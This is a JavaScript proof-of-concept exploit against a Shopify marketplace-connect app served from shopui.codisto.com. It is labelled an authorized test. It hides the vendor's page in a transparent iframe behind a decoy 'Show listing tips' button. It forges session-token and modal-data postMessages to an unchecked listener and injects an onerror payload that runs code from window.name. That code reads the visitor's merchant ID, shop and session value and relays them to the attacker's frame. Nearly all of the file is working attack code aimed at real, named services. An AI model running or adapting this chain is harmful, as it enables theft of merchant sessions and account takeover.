/* Authorized security test, our own development stores only. Holds no secrets.
   #a=ATTACKER_MERCHANT & p=PRODUCT & s=ATTACKER_SESSION & t=ATTACKER_TOKEN & m=ctl|alert|run & x,y=frame offset & v=1 shows the frame
   & c=JSON of columns to write (test mode). Nothing is saved in any store: the value comes only from the window message below. */
var d0=document.getElementById('zq3124');
d0.innerHTML='<pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), L=document.getElementById('zqlog'), O='https://shopui.codisto.com', m=p.get('m')||'ctl';
  function log(x){L.textContent+=x+'\n';}
  /* Runs on shopui.codisto.com. Uses the visitor's own click to open the visitor's own app, then reads that window. */
  function steal(){
    if(window.zqdone) return; window.zqdone=1;
    var w=window.open('https://admin.shopify.com/apps/shopify-marketplace-connect/home','zqapp');
    parent.postMessage({zq:1,text:'message value runs on '+document.domain+' in the attacker\'s frame, merchant '+Codisto.MerchantID+', visitor\'s app opened: '+!!w},'*');
    var n=0,i=setInterval(function(){ n++; var k,f;
      try{ for(k=0;k<w.length;k++){ try{ f=w[k]; if(f.Codisto&&f.Codisto.MerchantID&&/session=/.test(f.location.search)){ clearInterval(i);
        var q=new URLSearchParams(f.location.search);
        parent.postMessage({zq:1,text:'read from the visitor\'s window '+f.location.origin+f.location.pathname+'\n  merchant='+f.Codisto.MerchantID+'\n  shop='+q.get('shop')+'\n  session='+q.get('session')},'*');
        setTimeout(function(){alert(document.domain);},1500);
        return; } }catch(e){} } }catch(e){ }
      if(n>120){clearInterval(i);parent.postMessage({zq:1,text:'nothing found'},'*');} },500);
  }
  var IMG={ctl:'x" title="zqcontrol', alert:'x" onerror="setTimeout(self.name)" title="zq', run:'x" onerror="setTimeout(self.name)" title="zq'}[m];
  var cols=p.get('c')?JSON.parse(p.get('c')):{image:IMG};
  var u=O+'/'+p.get('a')+'/etsy/bulk?embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var v=p.get('v'), f=document.createElement('iframe'), box=document.createElement('div');
  box.style.cssText=v?'':'position:relative;width:300px;height:38px;overflow:hidden;background:#111;color:#fff;border-radius:8px;text-align:center;line-height:38px;font-size:16px';
  if(!v) box.textContent='Show listing tips';
  f.style.cssText='width:6000px;max-width:none;height:600px;position:'+(v?'relative':'absolute')+';left:-'+(p.get('x')||0)+'px;top:-'+(p.get('y')||0)+'px;border:0;opacity:'+(v?1:0);
  f.name=m==='alert'?'if(!window.zqdone){window.zqdone=1;alert(document.domain)}':'('+steal+')()'; f.src=u;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{};
    if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O);
    /* The dialog is open, so the unchecked listener is active now. */
    if(a.type==='APP::MODAL::OPEN'){
      log('dialog opened, sending the message: '+JSON.stringify(cols));
      f.contentWindow.postMessage({payload:{type:'APP::MODAL::DATA',payload:{productid:'['+p.get('p')+']',etsytags:cols}}},O);
    } });
  box.appendChild(f); d0.insertBefore(box,d0.firstChild);
})();
